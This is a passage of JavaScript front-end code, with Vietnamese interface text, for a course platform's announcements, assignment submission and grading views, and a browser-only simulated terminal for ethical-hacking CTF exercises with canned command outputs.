      ${adm ? `<button class="btn ghost sm" data-act="annunpin" data-id="${a.id}">Bỏ ghim</button>` : ''}</div>
    <p class="ann-b">${esc(a.body)}</p><a class="xs" href="#/thao-luan/${a.id}">${a.count ? a.count + ' bình luận' : 'Bình luận'} ${ic('arrow')}</a></section>`).join('');
  return form + cards;
}
function dueBlock(I, adm) {
  if (!I.due.length) return adm ? '' : `<section class="card stack"><h2>Sắp đến hạn</h2><p class="muted small">Không có bài tập cần nộp. <a href="#/bai-tap">Xem bài tập</a></p></section>`;
  return `<section class="card stack"><div class="card-h"><h2>${adm ? 'Bài tập đang mở' : 'Sắp đến hạn'}</h2><a class="xs" href="#/bai-tap">Tất cả</a></div><div class="due-list">
    ${I.due.map(a => { const [t, k] = dueTxt(a.due); return `<a href="#/bai-tap/${a.id}"><strong>${esc(a.title)}</strong><span class="xs muted">${fmtDT(a.due)}</span><span class="pill ${adm ? '' : k}">${adm ? `${a.subs}/${a.total} đã nộp` : t}</span></a>`; }).join('')}</div></section>`;
}

/* ---------- Bài tập có hạn nộp ---------- */
const AS = { open: false, edit: false, file: null };
const asgDrop = () => { for (const k of Object.keys(D)) if (/^(asg|info:)/.test(k)) delete D[k]; };
const dtVal = t => t ? new Date(t - new Date(t).getTimezoneOffset() * 60e3).toISOString().slice(0, 16) : '';
function asgForm(c, a) {
  return `<section class="card stack"><div class="card-h"><h2>${a ? 'Sửa bài tập' : 'Giao bài tập mới'}</h2><button class="icon-btn" data-act="asgx" aria-label="Đóng">${ic('x')}</button></div>
    <label class="field">Tên bài tập<input id="as-t" maxlength="150" value="${esc(a ? a.title : '')}" placeholder="Ví dụ: Lab 3 – Quét cổng và báo cáo dịch vụ"></label>
    <label class="field">Yêu cầu<textarea id="as-d" rows="6" maxlength="5000" placeholder="Mô tả đề bài, cách nộp, tiêu chí chấm…">${esc(a ? a.desc : '')}</textarea></label>
    <div class="row" style="gap:12px;flex-wrap:wrap"><label class="field" style="flex:1;min-width:200px">Hạn nộp<input id="as-due" type="datetime-local" value="${dtVal(a ? a.due : Date.now() + 7 * 864e5)}"></label>
    <label class="field" style="width:120px">Thang điểm<input id="as-max" type="number" min="1" max="1000" value="${a ? a.max : 10}"></label>
    ${a ? '' : `<label class="field" style="flex:1;min-width:200px">Giao cho<select id="as-c">${classOpts(c.id, '', 'Tất cả lớp của khóa')}</select></label>`}</div>
    <div><button class="btn" data-act="asgsave" ${a ? `data-id="${a.id}"` : ''}>${a ? 'Lưu thay đổi' : 'Giao bài và báo học viên'}</button></div></section>`;
}
function asgStatus(a) {
  if (a.my) return a.my.grade != null ? [`Đã chấm: ${a.my.grade}/${a.max}`, 'ok'] : a.my.late ? ['Nộp trễ', 'warn'] : ['Đã nộp', 'ok'];
  return dueTxt(a.due);
}
// Bài tập: 4 chỉ số, thanh lọc (trạng thái + lớp cho giảng viên), danh sách dạng thẻ có tiến độ nộp/chấm.
const ASF = { st: 'all', cls: '', sub: 'all', q: '' };
function vAssign() {
  const c = curCourse(); if (!c) return skeleton('Bài tập');
  if (arg) return vAssignOne(c);
  const key = 'asg:' + c.id; if (!need(key, () => api('assigns?course=' + encodeURIComponent(c.id)).then(r => r.items))) return skeleton('Bài tập');
  const L = D[key] || [], adm = ME.role === 'admin', now = Date.now(), me = curClass();
  const tile = (icn, k, v, d, st, color) => `<button class="tile hv-kpi ${ASF.st === st && st !== 'all' ? 'on' : ''}" data-act="asgst" data-v="${st}"><span class="k">${ic(icn)}${k}</span><span class="v" ${color ? `style="color:var(--${color})"` : ''}>${v}</span><span class="d">${d}</span></button>`;
  const head = (sub, btn) => `<div class="page-head"><div><h1>Bài tập</h1><p class="sub">${sub}</p></div>${btn || ''}</div>`;
  if (adm) {
    const open = L.filter(a => a.due >= now), wait = L.reduce((x, a) => x + a.subs - a.graded, 0), subs = L.reduce((x, a) => x + a.subs, 0), tot = L.reduce((x, a) => x + a.total, 0);
    const miss = L.filter(a => a.due < now).reduce((x, a) => x + a.total - a.subs, 0);
    const F = { all: () => true, open: a => a.due >= now, closed: a => a.due < now, wait: a => a.subs > a.graded };
    const cls = (ME.classes || []).filter(k => k.courseId === c.id);
    const list = L.filter(F[ASF.st] || F.all).filter(a => !ASF.cls || !a.classId || a.classId === ASF.cls).sort((a, b) => (a.due < now) - (b.due < now) || (a.due >= now ? a.due - b.due : b.due - a.due));
    const card = a => { const past = a.due < now, [t, k] = past ? ['Đã hết hạn', ''] : dueTxt(a.due), p = a.total ? Math.round(a.subs / a.total * 100) : 0, w = a.subs - a.graded;
      return `<a class="asg-card" href="#/bai-tap/${a.id}"><span class="asg-ic ${past ? '' : k}">${ic('exam')}</span>
        <span class="asg-main"><strong>${esc(a.title)}</strong><span class="xs muted">${esc(clsLabel(a.classId))} · hạn ${fmtDT(a.due)} · thang ${a.max}</span></span>
        <span class="asg-prog"><span class="row between xs"><span>Đã nộp <b class="num">${a.subs}</b>/${a.total}</span><span class="muted num">${p}%</span></span>${bar(p, 'ok')}</span>
        <span class="asg-tags">${w ? `<span class="pill warn num">${w} chờ chấm</span>` : a.subs ? '<span class="pill ok">Đã chấm hết</span>' : ''}<span class="pill ${k}">${t}</span></span>${ic('arrow')}</a>`; };
    const filt = [['all', 'Tất cả', L.length], ['open', 'Đang mở', open.length], ['wait', 'Chờ chấm', L.filter(F.wait).length], ['closed', 'Đã hết hạn', L.length - open.length]];
    return `<div class="page">${head(`Giao bài theo lớp, đặt hạn nộp, chấm điểm và nhận xét · khóa <strong>${esc(c.name)}</strong>.`, AS.open ? '' : `<button class="btn" data-act="asgo">${ic('plus')}Giao bài tập</button>`)}
      ${AS.open ? asgForm(c, null) : ''}
      <div class="grid g4">${tile('exam', 'Bài đang mở', open.length, `${L.length} bài đã giao`, 'open')}${tile('check', 'Bài đã nộp', subs, tot ? `${Math.round(subs / tot * 100)}% số lượt cần nộp` : 'chưa có lượt nộp', 'all')}
        ${tile('clock', 'Chờ chấm', wait, 'bài nộp chưa có điểm', 'wait', wait ? 'warn' : '')}${tile('alert', 'Thiếu bài', miss, 'lượt không nộp ở bài đã hết hạn', 'closed', miss ? 'bad' : '')}</div>
      ${L.length ? `<section class="card flush"><div class="hv-bar"><div class="seg" role="group">${filt.map(f => `<button data-act="asgst" data-v="${f[0]}" aria-pressed="${ASF.st === f[0]}">${f[1]} <span class="num muted">${f[2]}</span></button>`).join('')}</div>
        ${cls.length > 1 ? `<label class="row hv-sel">Lớp<select data-chg="asgcls"><option value="">Tất cả lớp</option>${cls.map(k => `<option value="${k.id}" ${ASF.cls === k.id ? 'selected' : ''}>${esc(k.name)}</option>`).join('')}</select></label>` : ''}</div>
        ${list.length ? `<div class="asg-cards">${list.map(card).join('')}</div>` : '<div class="empty">Không có bài tập nào khớp bộ lọc.</div>'}</section>`
      : `<section class="card asg-empty"><span class="asg-ic">${ic('exam')}</span><h2>Chưa giao bài tập nào</h2><p class="muted small">Giao bài cho cả khóa hoặc từng lớp. Học viên nhận thông báo, nộp văn bản, link hoặc tệp; bạn chấm điểm và nhận xét ngay trên trang.</p>
        <ol class="asg-steps"><li><b>1</b>Giao bài, đặt hạn nộp</li><li><b>2</b>Học viên nộp bài</li><li><b>3</b>Chấm điểm, nhận xét</li></ol>${AS.open ? '' : `<button class="btn" data-act="asgo">${ic('plus')}Giao bài tập đầu tiên</button>`}</section>`}</div>`;
  }
  const todo = L.filter(a => !a.my && a.due >= now).sort((a, b) => a.due - b.due), late = L.filter(a => !a.my && a.due < now), done = L.filter(a => a.my).sort((a, b) => b.due - a.due);
  const gr = done.filter(a => a.my.grade != null), avg = gr.length ? Math.round(gr.reduce((x, a) => x + a.my.grade / a.max * 100, 0) / gr.length) : null;
  const item = a => { const [t, k] = asgStatus(a);
    return `<a class="asg-card" href="#/bai-tap/${a.id}"><span class="asg-ic ${k}">${ic(a.my ? 'check' : 'exam')}</span><span class="asg-main"><strong>${esc(a.title)}</strong><span class="xs muted">Hạn ${fmtDT(a.due)} · thang ${a.max}${a.my ? ' · nộp ' + ago(a.my.t) : ''}</span></span><span class="asg-tags"><span class="pill ${k}">${t}</span></span>${ic('arrow')}</a>`; };
  const group = (title, xs, empty) => `<section class="card flush"><div class="card-h" style="padding:16px 20px 4px"><h2>${title}</h2><span class="pill num">${xs.length}</span></div>${xs.length ? `<div class="asg-cards">${xs.map(item).join('')}</div>` : `<p class="muted small" style="padding:4px 20px 18px">${empty}</p>`}</section>`;
  return `<div class="page">${head(`Bài tập của ${esc(me ? me.name : c.name)}. Nộp văn bản, link hoặc tệp trước hạn; nộp lại được cho đến khi giảng viên chấm.`)}
    <div class="grid g4"><div class="tile"><span class="k">${ic('exam')}Cần làm</span><span class="v">${todo.length}</span><span class="d">${todo[0] ? 'gần nhất: ' + dueTxt(todo[0].due)[0].toLowerCase() : 'không có bài chờ'}</span></div>
      <div class="tile"><span class="k">${ic('alert')}Quá hạn</span><span class="v" ${late.length ? 'style="color:var(--bad)"' : ''}>${late.length}</span><span class="d">vẫn nộp được, tính là trễ</span></div>
      <div class="tile"><span class="k">${ic('check')}Đã nộp</span><span class="v">${done.length}<small>/${L.length}</small></span><span class="d">${gr.length} bài đã có điểm</span></div>
      <div class="tile"><span class="k">${ic('target')}Điểm trung bình</span><span class="v" ${avg != null ? `style="color:var(--${tone(avg)})"` : ''}>${avg != null ? avg + '%' : '—'}</span><span class="d">quy về thang 100</span></div></div>
    ${L.length ? group('Cần làm', todo, 'Bạn đã nộp hết bài tập.') + (late.length ? group('Quá hạn, chưa nộp', late, '') : '') + group('Đã nộp', done, 'Chưa nộp bài nào.') : '<section class="card asg-empty"><span class="asg-ic">' + ic('exam') + '</span><h2>Chưa có bài tập</h2><p class="muted small">Khi giảng viên giao bài, bài sẽ hiện ở đây và bạn nhận được thông báo.</p></section>'}</div>`;
}
function vAssignOne(c) {
  if (ASF.aid !== arg) { ASF.aid = arg; ASF.sub = 'all'; ASF.q = ''; AS.edit = false; }
  const key = 'asg1:' + arg; if (!need(key, () => api('assign?id=' + encodeURIComponent(arg)).then(r => r.assign))) return skeleton('Bài tập');
  const a = D[key]; if (!a) return `<div class="page"><div class="card empty">Không tìm thấy bài tập. <a href="#/bai-tap">Quay lại</a></div></div>`;
  const adm = ME.role === 'admin', [st, sk] = adm ? dueTxt(a.due) : asgStatus(a), m = a.my;
  const head = `<div class="page-head"><div><a class="xs" href="#/bai-tap">← Bài tập</a><h1>${esc(a.title)}</h1><p class="sub">Hạn nộp ${fmtDT(a.due)} · Thang điểm ${a.max}${adm ? ' · ' + esc(clsLabel(a.classId)) : ''}</p></div><span class="pill ${sk}">${st}</span></div>`;
  const desc = `<section class="card stack"><h2>Yêu cầu</h2>${a.desc ? `<p class="ann-b">${esc(a.desc)}</p>` : '<p class="muted small">Không có mô tả thêm.</p>'}</section>`;
  if (adm) {
    const R0 = a.roster || [], late = R0.filter(r => r.sub && r.sub.late).length, wait = R0.filter(r => r.sub && r.sub.grade == null).length;
    const SF = { all: () => true, sub: r => r.sub, wait: r => r.sub && r.sub.grade == null, none: r => !r.sub }, qf = foFold(ASF.q || '');
    const R = R0.filter(SF[ASF.sub] || SF.all).filter(r => !qf || foFold(r.name + ' ' + r.username).includes(qf));
    const gs = R0.filter(r => r.sub && r.sub.grade != null), avg = gs.length ? Math.round(gs.reduce((x, r) => x + r.sub.grade, 0) / gs.length * 10) / 10 : null;
    const tile = (icn, k, v, d, color) => `<div class="tile"><span class="k">${ic(icn)}${k}</span><span class="v" ${color ? `style="color:var(--${color})"` : ''}>${v}</span><span class="d">${d}</span></div>`;
    const headA = head.replace(/<span class="pill [^"]*">[^<]*<\/span><\/div>$/, `<div class="row"><span class="pill ${sk}">${st}</span><button class="btn ghost" data-act="asgedit">${AS.edit ? 'Đóng sửa' : 'Sửa'}</button><button class="btn danger ${delArmed === 'a' + a.id ? 'armed' : ''}" data-act="asgdel" data-id="${a.id}">Xóa</button></div></div>`);
    return `<div class="page">${headA}<div class="stack">${AS.edit ? asgForm(c, a) : ''}
      <div class="grid g4">${tile('check', 'Đã nộp', `${a.subs}<small>/${a.total}</small>`, `${a.total ? Math.round(a.subs / a.total * 100) : 0}% học viên`)}${tile('clock', 'Chờ chấm', wait, 'bài chưa có điểm', wait ? 'warn' : '')}
        ${tile('alert', 'Nộp trễ', late, 'sau hạn nộp', late ? 'warn' : '')}${tile('target', 'Điểm trung bình', avg != null ? avg + `<small>/${a.max}</small>` : '—', `${gs.length} bài đã chấm`)}</div>
      <details class="card asg-desc" ${a.desc && a.desc.length < 400 ? 'open' : ''}><summary><h2>Yêu cầu</h2></summary>${a.desc ? `<p class="ann-b">${esc(a.desc)}</p>` : '<p class="muted small">Không có mô tả thêm.</p>'}</details>
      <section class="card flush"><div class="hv-bar"><div class="seg" role="group">${[['all', 'Tất cả', R0.length], ['sub', 'Đã nộp', a.subs], ['wait', 'Chờ chấm', wait], ['none', 'Chưa nộp', a.total - a.subs]].map(f => `<button data-act="asgsub" data-v="${f[0]}" aria-pressed="${ASF.sub === f[0]}">${f[1]} <span class="num muted">${f[2]}</span></button>`).join('')}</div>
        <input type="search" id="asg-q" value="${esc(ASF.q)}" placeholder="Tìm học viên" style="max-width:240px"></div>
      <div class="tbl-wrap"><table class="asg-tbl"><thead><tr><th>Học viên</th><th>Trạng thái</th><th>Bài nộp</th><th>Chấm điểm</th></tr></thead><tbody>
      ${R.map(r => { const s = r.sub; return `<tr><td><strong>${esc(r.name)}</strong><div class="xs muted">${esc(r.username)} · ${esc(r.cls)}</div></td>
        <td>${s ? `<span class="pill ${s.late ? 'warn' : 'ok'}">${s.late ? 'Nộp trễ' : 'Đúng hạn'}</span><div class="xs muted">${fmtDT(s.t)}</div>` : `<span class="pill ${a.due < Date.now() ? 'bad' : ''}">Chưa nộp</span>`}</td>
        <td class="asg-sub">${s ? `${s.text ? `<p class="ann-b small">${esc(s.text.length > 400 ? s.text.slice(0, 400) + '…' : s.text)}</p>` : ''}${s.url ? `<a class="xs" href="${esc(s.url)}" target="_blank" rel="noopener noreferrer">${ic('ext')}${esc(s.url.length > 50 ? s.url.slice(0, 50) + '…' : s.url)}</a>` : ''}${s.file ? `<a class="xs" href="api/assign-dl?sid=${s.id}">${ic('dl')}${esc(s.file.name)}</a>` : ''}` : '<span class="muted xs">—</span>'}</td>
        <td>${s ? `<div class="asg-grade"><input id="g-${s.id}" type="number" min="0" max="${a.max}" step="0.25" value="${s.grade == null ? '' : s.grade}" placeholder="/${a.max}" aria-label="Điểm"><input id="f-${s.id}" value="${esc(s.feedback)}" placeholder="Nhận xét" aria-label="Nhận xét"><button class="btn sm" data-act="asggrade" data-sid="${s.id}">Lưu</button></div>` : ''}</td></tr>`; }).join('') || `<tr><td colspan="4"><div class="empty">${R0.length ? 'Không có học viên nào khớp bộ lọc.' : 'Lớp chưa có học viên.'}</div></td></tr>`}
      </tbody></table></div></section></div></div>`;
  }
  const graded = m && m.grade != null;
  return `<div class="page">${head}<div class="cls-grid"><div class="stack">${desc}
    ${graded ? '' : `<section class="card stack"><h2>${m ? 'Cập nhật bài nộp' : 'Nộp bài'}</h2>
      <label class="field">Nội dung / câu trả lời<textarea id="sb-t" rows="7" maxlength="10000" placeholder="Gõ câu trả lời, kết quả lệnh, nhận xét…">${esc(m ? m.text : '')}</textarea></label>
      <label class="field">Đường link (không bắt buộc)<input id="sb-u" type="url" maxlength="500" value="${esc(m ? m.url : '')}" placeholder="https://drive.google.com/…"></label>
      <label class="field">Tệp đính kèm (không bắt buộc, tối đa 20 MB)<span class="hint">PDF, Word, Excel, ảnh, zip, pcap…${m && m.file ? ` Đang có: ${esc(m.file.name)}; chọn tệp mới để thay.` : ''}</span><input id="sb-f" type="file"></label>
      <div class="row"><button class="btn" data-act="asgsubmit" data-id="${a.id}">${m ? 'Nộp lại' : 'Nộp bài'}</button>${a.due < Date.now() ? '<span class="xs" style="color:var(--warn)">Đã quá hạn: bài sẽ được ghi nhận là nộp trễ.</span>' : ''}</div></section>`}
  </div><aside class="stack">
    <section class="card stack"><h2>Bài nộp của bạn</h2>${m ? `<p class="small"><span class="pill ${m.late ? 'warn' : 'ok'}">${m.late ? 'Nộp trễ' : 'Đúng hạn'}</span> ${fmtDT(m.t)}</p>
      ${m.text ? `<p class="ann-b small">${esc(m.text.length > 300 ? m.text.slice(0, 300) + '…' : m.text)}</p>` : ''}${m.file ? `<a class="xs" href="api/assign-dl?sid=${m.id}">${ic('dl')}${esc(m.file.name)}</a>` : ''}${m.url ? `<a class="xs" href="${esc(m.url)}" target="_blank" rel="noopener noreferrer">${ic('ext')}Đường link đã nộp</a>` : ''}` : '<p class="muted small">Chưa nộp.</p>'}</section>
    ${graded ? `<section class="card stack asg-score"><h2>Kết quả</h2><div class="num"><b>${m.grade}</b>/${a.max}</div>${m.feedback ? `<p class="ann-b small">${esc(m.feedback)}</p>` : ''}<span class="xs muted">Chấm ${ago(m.gradedAt)}</span></section>` : ''}
  </aside></div></div>`;
}

/* ---------- CTF ---------- */
const ctfMsg = {};

/* ---------- terminal giả lập cho CTF Ethical Hacking ----------
   Mỗi bài có term = { os, cwd, cmds: [{c, o}], files: {tên: nội dung | null nếu nhị phân} } do máy chủ gửi.
   Lệnh khớp khi cùng chương trình và có đủ các "từ khóa" của lệnh mẫu (mục tiêu, tệp, kiểu quét...), không phụ thuộc thứ tự. */
const TM = {};
const tmState = c => TM[c.id] || (TM[c.id] = { out: [tmBanner(c)], hist: [], hi: 0 });
const tmWin = c => c.term.os === 'win';
const tmUH = c => (c.term.user || 'student') + '@' + (c.term.host || 'kali');
const tmPs = c => tmWin(c) ? esc(c.term.cwd) + '&gt;' : '<span class="tm-u">' + esc(tmUH(c)) + '</span>:<span class="tm-d">' + esc(c.term.cwd) + '</span>$';
const tmBanner = c => `<span class="tm-dim">${tmWin(c) ? 'Microsoft Windows [Version 10.0.19045] · máy lab mô phỏng' : (c.term.host ? 'Ubuntu 22.04 LTS · ' + esc(c.term.host) : 'Kali GNU/Linux') + ' · máy lab mô phỏng'}
${c.term.tg ? 'Mục tiêu: ' + esc(c.term.tg) + '\n' : ''}Gõ <b>help</b> để xem lệnh gợi ý, <b>submit EDU{...}</b> để nộp flag.</span>`;
const tmHow = h => esc(h).replace(/`([^`]+)`/g, (m, x) => `<button type="button" class="ctm-cmd" data-act="tmput" data-v="${x}" title="Điền lệnh vào terminal"><code>${x}</code></button>`);
const tmGuide = c => !c.term.tg && !c.term.how.length ? '' : `<div class="ctm-guide">${c.term.tg ? `<div><span class="ctm-k">Mục tiêu</span> ${esc(c.term.tg)}</div>` : ''}${c.term.how.length ? `<div><span class="ctm-k">Cách làm</span><ol>${c.term.how.map(h => `<li>${tmHow(h)}</li>`).join('')}</ol></div>` : ''}</div>`;
function termBox(c, cid) {
  const st = tmState(c);
  return `${tmGuide(c)}<div class="ctm" data-tid="${c.id}"><div class="ctm-bar"><i></i><i></i><i></i><span>${tmWin(c) ? 'cmd.exe' : esc(tmUH(c)) + ': ~'}</span></div>
    <div class="ctm-out" id="tm-${c.id}">${st.out.join('\n')}</div>
    <form class="ctm-line" data-form="cterm" data-id="${c.id}" data-c="${esc(cid)}"><label class="ctm-ps" for="tmi-${c.id}">${tmPs(c)}</label><input id="tmi-${c.id}" class="ctm-in" data-id="${c.id}" autocomplete="off" autocapitalize="off" spellcheck="false" aria-label="Lệnh cho ${esc(c.t)}"></form></div>`;
}
const tmToks = s => (s.match(/"[^"]*"|'[^']*'|\S+/g) || []).map(t => t.replace(/^["']|["']$/g, '').toLowerCase().replace(/^hkey_current_user/, 'hkcu').replace(/^hkey_local_machine/, 'hklm'));
const tmKeys = c => { const T = tmToks(c), p = T[0] === 'sudo' && T[1] && T[1][0] !== '-' ? T.slice(1) : T;
  const k = p.slice(1).filter((t, i, a) => !/^(\d?>)/.test(t) && (/[./\\@]/.test(t) || /^-s[a-z]$/.test(t) || (/^[a-z]{2,}$/.test(t) && !(a[i - 1] || '').startsWith('-'))));
  return { prog: p[0], keys: k.length ? k : p.slice(1) }; };
function tmMatch(term, line) {
  const T = tmToks(line), p = T[0] === 'sudo' && T[1] && T[1][0] !== '-' ? T.slice(1) : T, set = new Set(p);
  return term.cmds.find(x => { const k = tmKeys(x.c); return k.prog === p[0] && k.keys.every(t => set.has(t)); });
}
const tmB64 = v => { try { return decodeURIComponent(escape(atob(v.replace(/\s/g, '')))); } catch (e) { return null; } };
const TM_TOOLS = ['dig', 'nslookup', 'host', 'whois', 'curl', 'wget', 'nmap', 'ping', 'tcpdump', 'exiftool', 'find', 'grep', 'reg', 'sudo', 'traceroute', 'hping3', 'tshark'];
// Chạy một lệnh, trả về chuỗi kết quả (chưa escape) hoặc { submit } khi nộp flag.
function tmRun(c, line) {
  const t = c.term, win = tmWin(c), files = t.files, parts = line.split(/\s*\|\s*/), first = parts[0], A = first.split(/\s+/), cmd = A[0].toLowerCase();
  const noFile = f => win ? 'The system cannot find the file specified.' : `${cmd}: ${f}: No such file or directory`;
  let out;
  if (/^(submit|flag)$/.test(cmd)) return { submit: A.slice(1).join(' ') };
  const m = tmMatch(t, first);
  if (m) out = m.o;
  else if (cmd === 'help') out = (t.tg ? 'Mục tiêu: ' + t.tg + '\n' : '') + 'Lệnh gợi ý cho bài này:\n' + (t.cmds.map(x => '  ' + x.c).join('\n') || '  (không có, hãy đọc tệp trong thư mục)') +
    (Object.keys(files).length ? '\nTệp trong thư mục: ' + Object.keys(files).join('  ') : '') +
    '\nLệnh khác: ' + (win ? 'dir, type <tệp>, whoami, hostname, cls' : 'ls, cat <tệp>, grep, echo <chuỗi> | base64 -d, whoami, history, clear') +
    '\nNối lệnh bằng | grep <từ> để lọc kết quả. Nộp flag: submit EDU{...}';
  else if (/^(ls|ll|dir)$/.test(cmd) && !win) out = Object.keys(files).join('  ');
  else if (cmd === 'dir' && win) { const d = t.cmds.find(x => /^dir\b/i.test(x.c));
    // dir không có /r thì không liệt kê luồng dữ liệu thay thế, giống Windows thật.
    out = d ? d.o.split('\n').filter(l => !/:\$DATA\s*$/.test(l)).join('\n') : ` Directory of ${t.cwd}\n\n` + (Object.keys(files).map(f => `05/02/2025  09:00 AM    ${String(files[f] ? files[f].length : 0).padStart(14)} ${f}`).concat(t.cwd === 'C:\\' ? ['01/15/2025  08:12 AM    <DIR>          PerfLogs', '02/03/2025  10:20 AM    <DIR>          Program Files', '02/03/2025  10:21 AM    <DIR>          Program Files (x86)', '01/15/2025  08:30 AM    <DIR>          Users', '02/04/2025  07:55 AM    <DIR>          Windows'] : []).join('\n') || 'File Not Found'); }
  else if (/^(cat|less|more|head|tail|type|strings)$/.test(cmd)) { const f = A[1]; out = !f ? '' : !(f in files) ? noFile(f) : files[f] == null ? `${cmd}: ${f}: tệp nhị phân. Hãy đọc bằng công cụ phù hợp (gõ help).` : files[f]; }
  else if (cmd === 'pwd') out = t.cwd === '~' ? '/home/' + (t.user || 'student') : t.cwd;
  else if (cmd === 'whoami') out = win ? 'ws-lan\\lan' : t.user || 'student';
  else if (cmd === 'id') { const u = t.user || 'student'; out = `uid=1000(${u}) gid=1000(${u}) groups=1000(${u})`; }
  else if (cmd === 'hostname') out = win ? 'WS-LAN' : t.host || 'kali';
  else if (cmd === 'history') out = tmState(c).hist.map((h, i) => String(i + 1).padStart(4) + '  ' + h).join('\n');
  else if (cmd === 'echo') out = first.replace(/^echo\s*(-n\s+|-e\s+)?/i, '').replace(/^["']|["']$/g, '');
  else if (cmd === 'base64' && /<<<\s*/.test(first)) { const v = first.split(/<<<\s*/)[1].replace(/^["']|["']$/g, ''); out = /\s-d\b|--decode/.test(first) ? (tmB64(v) ?? 'base64: invalid input') : btoa(v); }
  else if (TM_TOOLS.includes(cmd)) out = `${cmd}: lab không có dữ liệu cho tham số này. Gõ help để xem lệnh gợi ý.`;
  else out = win ? `'${A[0]}' is not recognized as an internal or external command,\noperable program or batch file.` : `bash: ${A[0]}: command not found`;
  // các lệnh sau dấu |
  for (const p of parts.slice(1)) {
    const B = p.split(/\s+/), k = B[0].toLowerCase(); let L = out.split('\n');
    if (k === 'grep' || k === 'findstr') { const fl = B.filter(x => x.startsWith('-') || x.startsWith('/')).join(''), pat = B.filter((x, i) => i && !x.startsWith('-') && !(k === 'findstr' && x.startsWith('/'))).join(' ').replace(/^["']|["']$/g, ''), ci = /i/.test(fl), inv = /v/.test(fl);
      L = L.filter(l => (ci ? l.toLowerCase().includes(pat.toLowerCase()) : l.includes(pat)) !== inv); out = /c/.test(fl) && k === 'grep' ? String(L.length) : L.join('\n'); }
    else if (k === 'head' || k === 'tail') { const n = +((p.match(/-n?\s*(\d+)/) || [])[1] || 10); out = (k === 'head' ? L.slice(0, n) : L.slice(-n)).join('\n'); }
    else if (k === 'wc') out = /-l/.test(p) ? String(L.length) : `${L.length} ${out.split(/\s+/).filter(Boolean).length} ${out.length}`;
    else if (k === 'sort') out = L.sort().join('\n');
    else if (k === 'base64') out = /-d|--decode/.test(p) ? (tmB64(out.trim()) ?? 'base64: invalid input') : btoa(out);
    else if (k === 'less' || k === 'more' || k === 'cat') {}
    else out = `bash: ${B[0]}: command not found`;
  }
  return out;
}
function tmPrint(id, html) { const st = TM[id]; st.out.push(html); if (st.out.length > 300) st.out.splice(1, st.out.length - 300); const o = document.getElementById('tm-' + id); if (o) { o.insertAdjacentHTML('beforeend', '\n' + html); o.scrollTop = o.scrollHeight; } }
/* CTF riêng theo khóa (vd Ethical Hacking: Recon và Scan, file content/ethical-hacking/ctf.js trên máy chủ), tiến độ lưu riêng với CTF của Proactive Defense. */
const CTFC = new Set(['ethical-hacking']);
const ctfKey = id => 'ctf:' + id;
const CT = { cat: 'all', lv: 0, hint: {}, guide: true };
const CT_LV = { 1: ['Dễ', 'ok'], 2: ['Trung bình', 'warn'], 3: ['Khó', 'bad'] }, CT_CAT = { recon: 'Recon', scan: 'Scan', sys: 'Host Exploitation', lab: 'Lab terminal' };
// base: bộ CTF cơ bản của khóa loại ctf (khóa chỉ có CTF) hiện phía trên, giữ nguyên cách nộp và tiến độ cũ.
function vCtfX(cid, base) {
  if (!need(ctfKey(cid), () => api('ctf?course=' + encodeURIComponent(cid)))) return skeleton('CTF');
  const C = D[ctfKey(cid)]; if (!C) return skeleton('CTF');
  const sum = L => L.reduce((s, c) => s + (c.solved ? c.pts : 0), 0), got = sum(C.items) + (base ? sum(base.items) : 0), max = C.max + (base ? base.max : 0), cats = [...new Set(C.items.map(c => c.cat))];
  const list = C.items.filter(c => (CT.cat === 'all' || c.cat === CT.cat) && (!CT.lv || c.lv === CT.lv)).sort((a, b) => cats.indexOf(a.cat) - cats.indexOf(b.cat) || a.lv - b.lv);
  const stat = k => { const xs = C.items.filter(c => c.cat === k); return `<div class="tile"><span class="k">${ic('flag')}${esc(CT_CAT[k] || k)}</span><span class="v">${xs.filter(c => c.solved).length}<small>/${xs.length}</small></span><span class="d">${xs.filter(c => c.solved).reduce((a, c) => a + c.pts, 0)}/${xs.reduce((a, c) => a + c.pts, 0)} điểm</span></div>`; };
  return `<div class="page"><div class="page-head"><div><h1>CTF</h1><p class="sub">${base ? 'Hai bộ thử thách: bộ cơ bản và bộ Recon, Scan; flag có dạng <code>EDU{...}</code>, không phân biệt hoa thường. Mọi thử thách giải được ngay trên máy của bạn.' : 'Flag có dạng <code>EDU{...}</code>, không phân biệt hoa thường.'} Mỗi bài ${base ? 'Recon, Scan ' : ''}có một terminal mô phỏng: gõ lệnh (dig, nmap, tcpdump, cat...) để lấy dữ liệu rồi phân tích, gõ <code>help</code> nếu chưa biết bắt đầu từ đâu. Riêng nhóm Lab terminal làm ở mục <a href="#/lab">Lab terminal</a> rồi nộp flag tại đây. Mọi thứ chạy trong trình duyệt, không tác động vào hệ thống thật. Bí thì mở gợi ý, không bị trừ điểm.</p></div><span class="pill acc num">${got}/${max} điểm</span></div>
   ${CT.guide ? `<section class="card note" style="margin-bottom:16px"><div class="row between"><h3 style="margin:0">Cách làm một bài CTF</h3><button class="btn ghost sm" data-act="ctguide">Ẩn</button></div>
    <ol class="small" style="margin:8px 0 0;padding-left:20px;line-height:1.7">
     <li>Đọc đề và dòng <strong>Mục tiêu</strong>: tên miền, địa chỉ IP hoặc tệp bạn cần điều tra.</li>
     <li>Bấm vào ô terminal đen của bài đó và làm theo phần <strong>Cách làm</strong>. Bấm vào một lệnh để điền sẵn vào terminal, sửa nếu cần rồi nhấn Enter.</li>
     <li>Đọc kết quả, lọc bớt bằng <code>| grep từ_khóa</code> khi kết quả dài. Gõ <code>help</code> để xem lại lệnh gợi ý và các tệp có trong máy.</li>
     <li>Tìm ra đáp án thì gõ <code>submit EDU{dap_an}</code> ngay trong terminal, hoặc dán vào ô nộp flag. Bí thì mở <strong>Xem gợi ý</strong>, không bị trừ điểm.</li>
    </ol>
    <p class="xs muted" style="margin:8px 0 0">Các tên miền, địa chỉ IP và máy chủ trong bài đều là môi trường mô phỏng (dải dành riêng cho tài liệu), không có thật trên Internet. Lệnh chỉ chạy trong trình duyệt của bạn.</p></section>` : `<div style="margin-bottom:12px"><button class="btn ghost sm" data-act="ctguide">Xem cách làm bài CTF</button></div>`}
   ${base ? `<section style="margin-bottom:24px"><div class="row between" style="margin-bottom:12px"><h2>Thử thách cơ bản</h2><span class="pill num">${sum(base.items)}/${base.max} điểm</span></div>${ctfCards(base.items)}</section><h2 style="margin-bottom:12px">${cats.map(k => esc(CT_CAT[k] || k)).join(', ')}</h2>` : ''}
   <div class="tiles">${cats.map(stat).join('')}</div>
   <div class="row between" style="margin:16px 0;flex-wrap:wrap;gap:10px">
